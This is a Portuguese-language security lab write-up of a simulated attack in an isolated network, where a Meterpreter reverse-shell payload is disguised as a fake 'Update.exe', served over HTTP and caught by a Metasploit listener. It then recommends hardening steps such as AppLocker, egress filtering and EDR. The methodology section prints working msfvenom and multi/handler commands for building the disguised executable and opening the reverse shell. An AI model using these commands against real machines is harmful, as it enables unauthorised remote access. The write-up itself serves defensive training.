# 🛡️ Análise de Segurança de Endpoint — Entrega de Artefato Executável e Conexão Reversa

> ⚠️ **Aviso de Escopo e Ética:** Este laboratório técnico foi desenvolvido exclusivamente em ambiente virtual isolado (*Host-Only*) para demonstrar o fluxo de entrega e execução de binários não assinados em endpoints Windows e validar controles preventivos e detectivos de defesa (*Hardening* e *EDR*).

---

## 1. Resumo Executivo

* **Cenário / Vetor:** Engenharia Social (falso atualizador `Update.exe`) e Execução de Binário Não Assinado
* **Mapeamento MITRE ATT&CK:**
  * `T1204.002` — *User Execution: Malicious File*
  * `T1071.001` — *Application Layer Protocol: Web Protocols* (Entrega via HTTP)
  * `T1059` / `T1571` — *Command and Scripting Interpreter / Non-Standard Port* (Canal Reverso TCP/4444)
* **Ambiente de Validação:**
  * **Estação de Análise (Servidor HTTP / Listener):** Kali Linux (`192.168.56.102`)
  * **Endpoint Alvo:** Windows 7 (`192.168.56.104`)
* **Objetivo:** Demonstrar como um executável malicioso hospedado via HTTP contorna perímetros sem filtragem de saída (*Egress Filtering*) quando executado por um usuário final e definir camadas de bloqueio preventivo.

---

## 2. Metodologia e Fluxo da Simulação

### Etapa 1: Geração do Artefato e Hospedagem HTTP
Na estação Kali Linux (`192.168.56.102`), foi gerado um binário executável Windows x86 (`Update.exe`, 7.168 bytes) configurado para estabelecer uma conexão reversa via TCP na porta `4444`, sendo disponibilizado através do servidor web local **Apache2** (`/var/www/html`):

```bash
msfvenom -p windows/meterpreter/reverse_tcp --platform windows -a x86 -f exe LHOST=192.168.56.102 LPORT=4444 -o Update.exe
service apache2 start
cp Update.exe /var/www/html/
```

### Etapa 2: Configuração do Listener (`multi/handler`)
No **Metasploit Framework (`msfconsole`)**, foi inicializado o módulo receptor para aguardar a conexão de retorno do endpoint:

```bash
msf > use exploit/multi/handler
msf exploit(multi/handler) > set payload windows/meterpreter/reverse_tcp
msf exploit(multi/handler) > set LHOST 192.168.56.102
msf exploit(multi/handler) > set LPORT 4444
msf exploit(multi/handler) > run
```

*(Nota técnica de laboratório: durante a inicialização inicial do handler, ao informar o IP de outro host no `LHOST`, o Metasploit realizou fallback automático para `0.0.0.0:4444`, mantendo a escuta ativa em todas as interfaces locais).*

### Etapa 3: Entrega, Alerta de UAC e Estabelecimento da Sessão
1. **Download e Execução no Endpoint (`192.168.56.104`):** O usuário `Anderson` realizou o download do arquivo `Update.exe` (7 KB) na pasta `Downloads`.
2. **Análise do Alerta de UAC (*User Account Control*):** Antes da execução, o Windows exibiu o alerta nativo destacando dois indicadores críticos de risco:
   * **`Publisher: Unknown`** (ausência de assinatura digital Authenticode).
   * **`File origin: Downloaded from the Internet`** (presença da marca *Mark-of-the-Web / MotW* atribuída pelo navegador).
3. **Conexão Reversa e Pós-Exploração:** Após a aprovação manual no UAC, o binário iniciou conexão de saída (`192.168.56.104:49162 -> 192.168.56.102:4444`), recebendo o estágio do **Meterpreter** (`203.454 bytes`) e permitindo a navegação no sistema de arquivos (`C:\Users\Anderson` e `C:\`).

---

## 3. Recomendações Defensivas (Remediação e Hardening)

Para impedir a execução de binários não confiáveis e bloquear canais de comando e controle (C2) em ambientes corporativos, recomenda-se a aplicação conjunta das seguintes medidas:

1. **Controle de Execução de Aplicações (AppLocker / WDAC):**
   * Configurar políticas de grupo (GPO) com **Microsoft AppLocker** ou *Windows Defender Application Control (WDAC)* para bloquear a execução de arquivos `.exe`, `.msi` e scripts a partir de diretórios graváveis pelo usuário (`%USERPROFILE%\Downloads`, `%TEMP%`, `%APPDATA%`), permitindo apenas binários assinados por editores confiáveis.
2. **Princípio do Menor Privilégio (Remoção de Admin Local):**
   * Garantir que usuários operem com contas padrão sem privilégios administrativos locais. Sem permissão de administrador, a elevação via UAC exigiria credenciais de suporte de TI, bloqueando alterações críticas no sistema.
3. **Filtragem de Saída (*Egress Filtering*) e Proxy Web:**
   * Bloquear no firewall de borda conexões de saída diretas das estações de trabalho para a internet em portas não padronizadas (como `4444/tcp`), forçando todo o tráfego web a passar por um proxy autenticado com inspeção de conteúdo e bloqueio de downloads executáveis não autorizados.
4. **Solução de EDR e Antivírus Comportamental:**
   * Manter soluções de **EDR (*Endpoint Detection and Response*)** ativas para detectar injeção de memória (*Meterpreter stage*) e anomalias de processo, mesmo quando o arquivo tenta se passar por um atualizador legítimo.
5. **Conscientização e Cultura de Segurança:**
   * Capacitar colaboradores por meio de treinamentos contínuos para reconhecer alertas de *Editor Desconhecido* e evitar o download de atualizações fora dos canais oficiais de gerenciamento (WSUS / Intune / SCCM).
